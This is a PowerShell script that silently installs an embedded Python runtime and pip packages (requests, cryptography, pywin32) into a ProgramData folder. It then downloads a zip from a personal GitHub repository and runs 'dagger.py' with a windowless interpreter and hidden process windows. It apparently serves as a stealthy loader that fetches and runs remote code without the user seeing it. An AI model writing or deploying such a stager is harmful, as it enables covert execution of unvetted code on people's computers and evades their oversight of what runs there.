# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "C:\ProgramData\DaggerTemp"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Download function
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    
    # Silently download with curl
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error
    
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
}

$PythonExe = "$PythonPath\python.exe"
$PythonWExe = "$PythonPath\pythonw.exe" # Crucial: pythonw.exe has no window

# 3. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath

    # Install pip silently
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden

    # Enable 'site'
    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }

    # Install libraries silently
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden
}

# 4. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force -ErrorAction SilentlyContinue

# 5. Fix GitHub Folder Structure
$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Exit # Exit silently if script not found
}

# ==========================================
# 6. Run Application Invisibly
# ==========================================
Set-Location (Split-Path $TargetScript)

# Launch the script using pythonw.exe and force it hidden
Start-Process -FilePath $PythonWExe -ArgumentList "$EntryScript" -WindowStyle Hidden